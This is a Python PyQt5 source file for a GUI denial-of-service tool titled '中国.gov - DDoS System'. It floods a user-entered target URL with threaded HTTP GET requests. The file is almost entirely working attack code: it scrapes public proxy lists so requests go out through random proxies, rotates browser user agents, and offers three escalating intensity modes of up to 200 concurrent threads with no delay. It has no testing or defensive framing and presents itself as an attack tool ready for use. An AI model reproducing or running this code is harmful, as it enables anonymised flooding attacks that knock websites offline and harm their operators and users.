import sys
import requests
import random
import threading
import time
from datetime import datetime
from PyQt5.QtWidgets import (
    QApplication, QMainWindow, QVBoxLayout, QHBoxLayout, QWidget, QLabel,
    QLineEdit, QPushButton, QTextEdit, QComboBox, QProgressBar, QGridLayout
)
from PyQt5.QtCore import Qt, QThread, pyqtSignal, QTimer, QPropertyAnimation, pyqtProperty
from PyQt5.QtGui import QPixmap, QPalette, QBrush, QPainter, QColor, QFont, QLinearGradient

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
]

def scrape_proxies():
    """Ultra-fast proxy scraping with multiple threads"""
    proxy_sources = [
        "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=1000",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://www.proxy-list.download/api/v1/get?type=http",
        "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    ]
    
    proxies = []
    threads = []
    
    def fetch_proxies(url):
        try:
            response = requests.get(url, timeout=3)
            proxies.extend(response.text.strip().split('\n'))
        except:
            pass
    
    for url in proxy_sources:
        thread = threading.Thread(target=fetch_proxies, args=(url,))
        threads.append(thread)
        thread.start()
    
    for thread in threads:
        thread.join(timeout=5)
    
    return list(set([p.strip() for p in proxies if p.strip()]))

class RainbowAnimator:
    def __init__(self):
        self.hue = 0
        self.speed = 1
    
    def get_color(self):
        """Get current rainbow color based on hue"""
        color = QColor()
        color.setHsv(self.hue, 255, 255)
        self.hue = (self.hue + self.speed) % 360
        return color
    
    def get_dark_color(self):
        """Get darker version for backgrounds"""
        color = QColor()
        color.setHsv(self.hue, 200, 100)
        return color
    
    def get_light_color(self):
        """Get lighter version for text"""
        color = QColor()
        color.setHsv(self.hue, 255, 255)
        return color

class AttackThread(QThread):
    log_signal = pyqtSignal(str)
    update_progress = pyqtSignal(int)
    stats_signal = pyqtSignal(str)

    def __init__(self, url, num_requests, attack_mode):
        super().__init__()
        self.url = url
        self.num_requests = num_requests
        self.attack_mode = attack_mode
        self.proxies = []
        self.running = True
        self.requests_sent = 0
        self.start_time = None

    def run(self):
        self.start_time = datetime.now()
        self.log_signal.emit("系统激活 - 最大火力启动!\n")
        
        # Fast proxy loading in background
        proxy_thread = threading.Thread(target=self.load_proxies)
        proxy_thread.start()

        # Attack parameters based on mode
        if self.attack_mode == "闪电战":
            threads_per_batch = 50
            request_delay = 0.001
        elif self.attack_mode == "地狱火":
            threads_per_batch = 100
            request_delay = 0.0
        else:  # 末日审判
            threads_per_batch = 200
            request_delay = 0.0

        # Main attack loop
        while self.requests_sent < self.num_requests and self.running:
            batch_size = min(threads_per_batch, self.num_requests - self.requests_sent)
            threads = []
            
            for i in range(batch_size):
                if not self.running:
                    break
                    
                thread = threading.Thread(target=self.send_request)
                threads.append(thread)
                thread.start()
                
                if request_delay > 0:
                    time.sleep(request_delay)
            
            # Wait for batch completion
            for thread in threads:
                thread.join(timeout=2)
            
            self.update_progress.emit(int((self.requests_sent / self.num_requests) * 100))
            
            # Update stats every 1000 requests
            if self.requests_sent % 1000 == 0:
                self.update_stats()

        if self.running:
            self.log_signal.emit(f"\n任务完成 - 已发送 {self.requests_sent} 个请求")
            self.update_stats()

    def load_proxies(self):
        """Load proxies in background"""
        self.proxies = scrape_proxies()
        if self.proxies:
            self.log_signal.emit(f"代理舰队部署: {len(self.proxies)} 个单位")

    def send_request(self):
        """Send request with optimized performance"""
        try:
            headers = {
                "User-Agent": random.choice(USER_AGENTS),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Accept-Encoding": "gzip, deflate",
                "Connection": "keep-alive",
                "Upgrade-Insecure-Requests": "1"
            }
            
            proxy = None
            if self.proxies:
                proxy = {"http": random.choice(self.proxies), "https": random.choice(self.proxies)}
            
            # Non-blocking request
            requests.get(self.url, headers=headers, proxies=proxy, timeout=2, verify=False)
            
            self.requests_sent += 1
            
            if self.requests_sent % 100 == 0:
                self.log_signal.emit(f"[{datetime.now().strftime('%H:%M:%S')}] 攻击 #{self.requests_sent}")

        except:
            # Silent fail - continue attack
            pass

    def update_stats(self):
        """Update performance statistics"""
        if self.start_time:
            elapsed = (datetime.now() - self.start_time).total_seconds()
            if elapsed > 0:
                rps = self.requests_sent / elapsed
                self.stats_signal.emit(f"RPS: {rps:.1f} | 请求: {self.requests_sent}")

    def stop(self):
        self.running = False
        self.log_signal.emit("\n用户终止攻击")

class RainbowWidget(QWidget):
    def __init__(self, animator, parent=None):
        super().__init__(parent)
        self.animator = animator
        self.setAttribute(Qt.WA_TranslucentBackground)

    def paintEvent(self, event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.Antialiasing)
        
        # Create rainbow gradient background
        gradient = QLinearGradient(0, 0, self.width(), self.height())
        
        # Add rainbow colors to gradient
        colors = []
        for i in range(6):
            hue = (self.animator.hue + i * 60) % 360
            color = QColor()
            color.setHsv(hue, 255, 255)
            colors.append(color)
        
        for i, color in enumerate(colors):
            gradient.setColorAt(i / 5, color)
        
        # Semi-transparent dark overlay
        painter.fillRect(self.rect(), gradient)
        painter.fillRect(self.rect(), QColor(0, 0, 0, 120))

class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("中国.gov - DDoS System")
        self.setFixedSize(650, 500)
        
        # Initialize rainbow animator
        self.animator = RainbowAnimator()
        
        # Make the main window transparent
        self.setAttribute(Qt.WA_TranslucentBackground)
        self.setWindowFlags(Qt.FramelessWindowHint)
        self.setStyleSheet("background: transparent;")
        
        central_widget = QWidget()
        central_widget.setAttribute(Qt.WA_TranslucentBackground)
        self.setCentralWidget(central_widget)
        
        # Main horizontal layout
        main_layout = QHBoxLayout(central_widget)
        main_layout.setContentsMargins(10, 10, 10, 10)
        main_layout.setSpacing(10)

        # Left panel - Controls
        self.left_panel = RainbowWidget(self.animator)
        left_layout = QVBoxLayout(self.left_panel)
        left_layout.setContentsMargins(12, 12, 12, 12)
        left_layout.setSpacing(8)

        # Title with rainbow effect
        self.title = QLabel("中国.gov")
        self.title.setStyleSheet("""
            font-size: 24px; 
            font-weight: bold; 
            font-family: 'Microsoft YaHei';
            background: transparent;
        """)
        self.title.setAlignment(Qt.AlignCenter)
        left_layout.addWidget(self.title)

        left_layout.addSpacing(10)

        # Configuration grid
        config_grid = QGridLayout()
        config_grid.setSpacing(6)

        # Target URL
        url_label = QLabel("目标主机:")
        url_label.setStyleSheet("""
            font-size: 10px; 
            background: transparent; 
            font-family: 'Microsoft YaHei';
        """)
        config_grid.addWidget(url_label, 0, 0)

        self.url_input = QLineEdit()
        self.url_input.setPlaceholderText("https://target-domain.com")
        self.url_input.setStyleSheet("""
            QLineEdit {
                background: rgba(0, 0, 0, 150);
                border: 1px solid rgba(255, 255, 255, 100);
                color: white;
                padding: 6px;
                font-size: 10px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
            }
            QLineEdit:focus {
                border: 1px solid rgba(255, 255, 255, 200);
            }
        """)
        config_grid.addWidget(self.url_input, 0, 1)

        # Request Volume
        requests_label = QLabel("攻击强度:")
        requests_label.setStyleSheet("""
            font-size: 10px; 
            background: transparent; 
            font-family: 'Microsoft YaHei';
        """)
        config_grid.addWidget(requests_label, 1, 0)

        self.requests_input = QLineEdit()
        self.requests_input.setPlaceholderText("25000")
        self.requests_input.setText("25000")
        self.requests_input.setStyleSheet("""
            QLineEdit {
                background: rgba(0, 0, 0, 150);
                border: 1px solid rgba(255, 255, 255, 100);
                color: white;
                padding: 6px;
                font-size: 10px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
            }
        """)
        config_grid.addWidget(self.requests_input, 1, 1)

        # Attack Mode
        mode_label = QLabel("攻击模式:")
        mode_label.setStyleSheet("""
            font-size: 10px; 
            background: transparent; 
            font-family: 'Microsoft YaHei';
        """)
        config_grid.addWidget(mode_label, 2, 0)

        self.mode_selector = QComboBox()
        self.mode_selector.addItems(["闪电战", "地狱火", "末日审判"])
        self.mode_selector.setStyleSheet("""
            QComboBox {
                background: rgba(0, 0, 0, 150);
                border: 1px solid rgba(255, 255, 255, 100);
                color: white;
                padding: 6px;
                font-size: 10px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
            }
            QComboBox QAbstractItemView {
                background: rgba(0, 0, 0, 200);
                color: white;
                border: 1px solid rgba(255, 255, 255, 100);
                selection-background-color: rgba(255, 255, 255, 50);
            }
        """)
        config_grid.addWidget(self.mode_selector, 2, 1)

        left_layout.addLayout(config_grid)

        # Stats display
        self.stats_label = QLabel("")
        self.stats_label.setStyleSheet("""
            font-size: 9px; 
            background: transparent; 
            font-family: 'Microsoft YaHei';
            font-weight: bold;
        """)
        self.stats_label.setAlignment(Qt.AlignCenter)
        left_layout.addWidget(self.stats_label)

        # Progress Bar
        self.progress_bar = QProgressBar()
        self.progress_bar.setStyleSheet("""
            QProgressBar {
                border: 1px solid rgba(255, 255, 255, 100);
                background: rgba(0, 0, 0, 150);
                text-align: center;
                color: white;
                font-size: 8px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
            }
            QProgressBar::chunk {
                border-radius: 2px;
            }
        """)
        left_layout.addWidget(self.progress_bar)

        # Control Buttons - Horizontal layout
        button_layout = QHBoxLayout()
        
        self.start_button = QPushButton("开始攻击")
        self.start_button.setStyleSheet("""
            QPushButton {
                background: rgba(0, 0, 0, 180);
                border: 2px solid rgba(255, 255, 255, 150);
                color: white;
                padding: 8px 12px;
                font-weight: bold;
                font-size: 10px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
                min-width: 80px;
            }
            QPushButton:hover {
                background: rgba(255, 255, 255, 30);
                border: 2px solid rgba(255, 255, 255, 200);
            }
        """)
        self.start_button.clicked.connect(self.start_attack)
        button_layout.addWidget(self.start_button)

        self.stop_button = QPushButton("停止")
        self.stop_button.setStyleSheet("""
            QPushButton {
                background: rgba(0, 0, 0, 180);
                border: 2px solid rgba(255, 255, 255, 100);
                color: rgba(255, 255, 255, 150);
                padding: 8px 12px;
                font-weight: bold;
                font-size: 10px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
                min-width: 80px;
            }
            QPushButton:hover {
                background: rgba(255, 0, 0, 50);
                border: 2px solid rgba(255, 100, 100, 200);
            }
        """)
        self.stop_button.setEnabled(False)
        self.stop_button.clicked.connect(self.stop_attack)
        button_layout.addWidget(self.stop_button)

        left_layout.addLayout(button_layout)

        # Right panel - Log output
        self.right_panel = RainbowWidget(self.animator)
        right_layout = QVBoxLayout(self.right_panel)
        right_layout.setContentsMargins(12, 12, 12, 12)

        self.log_title = QLabel("战斗日志")
        self.log_title.setStyleSheet("""
            font-size: 12px; 
            font-weight: bold; 
            background: transparent; 
            font-family: 'Microsoft YaHei';
        """)
        right_layout.addWidget(self.log_title)

        self.log_output = QTextEdit()
        self.log_output.setStyleSheet("""
            QTextEdit {
                background: rgba(0, 0, 0, 150);
                border: 1px solid rgba(255, 255, 255, 100);
                color: white;
                font-size: 9px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
            }
        """)
        right_layout.addWidget(self.log_output)

        # Add panels to main layout
        main_layout.addWidget(self.left_panel, 1)
        main_layout.addWidget(self.right_panel, 2)

        self.attack_thread = None

        # Setup rainbow animation timer
        self.rainbow_timer = QTimer()
        self.rainbow_timer.timeout.connect(self.update_rainbow_colors)
        self.rainbow_timer.start(50)  # Update every 50ms for smooth animation

        # Add drag functionality for frameless window
        self.dragging = False
        self.offset = None

    def update_rainbow_colors(self):
        """Update all rainbow colors"""
        current_color = self.animator.get_color()
        light_color = self.animator.get_light_color()
        
        # Update title color
        self.title.setStyleSheet(f"""
            color: {light_color.name()}; 
            font-size: 24px; 
            font-weight: bold; 
            font-family: 'Microsoft YaHei';
            background: transparent;
        """)
        
        # Update labels
        for label in [self.log_title, self.stats_label]:
            label.setStyleSheet(f"""
                color: {light_color.name()}; 
                font-size: {label.font().pointSize()}px; 
                background: transparent; 
                font-family: 'Microsoft YaHei';
                font-weight: bold;
            """)
        
        # Update progress bar
        self.progress_bar.setStyleSheet(f"""
            QProgressBar {{
                border: 1px solid rgba(255, 255, 255, 100);
                background: rgba(0, 0, 0, 150);
                text-align: center;
                color: white;
                font-size: 8px;
                font-family: 'Microsoft YaHei';
                border-radius: 3px;
            }}
            QProgressBar::chunk {{
                background: {light_color.name()};
                border-radius: 2px;
            }}
        """)
        
        # Force repaint of rainbow panels
        self.left_panel.update()
        self.right_panel.update()

    def mousePressEvent(self, event):
        if event.button() == Qt.LeftButton:
            self.dragging = True
            self.offset = event.globalPos() - self.pos()

    def mouseMoveEvent(self, event):
        if self.dragging and self.offset is not None:
            self.move(event.globalPos() - self.offset)

    def mouseReleaseEvent(self, event):
        if event.button() == Qt.LeftButton:
            self.dragging = False
            self.offset = None

    def log_message(self, message):
        self.log_output.append(message)

    def update_stats(self, stats):
        self.stats_label.setText(stats)

    def start_attack(self):
        url = self.url_input.text().strip()
        num_requests_str = self.requests_input.text().strip()

        if not url.startswith(("http://", "https://")):
            self.log_message("错误: 无效的目标URL格式")
            return

        if not num_requests_str.isdigit() or int(num_requests_str) <= 0:
            self.log_message("错误: 无效的攻击强度值")
            return

        self.start_button.setEnabled(False)
        self.stop_button.setEnabled(True)
        self.url_input.setEnabled(False)
        self.requests_input.setEnabled(False)
        self.mode_selector.setEnabled(False)

        self.progress_bar.setValue(0)
        self.log_output.clear()

        num_requests = int(num_requests_str)
        attack_mode = self.mode_selector.currentText()

        self.attack_thread = AttackThread(url, num_requests, attack_mode)
        self.attack_thread.log_signal.connect(self.log_message)
        self.attack_thread.update_progress.connect(self.progress_bar.setValue)
        self.attack_thread.stats_signal.connect(self.update_stats)
        self.attack_thread.start()

    def stop_attack(self):
        if self.attack_thread and self.attack_thread.isRunning():
            self.attack_thread.stop()
            self.attack_thread.wait()

        self.start_button.setEnabled(True)
        self.stop_button.setEnabled(False)
        self.url_input.setEnabled(True)
        self.requests_input.setEnabled(True)
        self.mode_selector.setEnabled(True)

if __name__ == "__main__":
    app = QApplication(sys.argv)
    app.setFont(QFont("Microsoft YaHei", 9))
    window = MainWindow()
    window.show()
    sys.exit(app.exec_())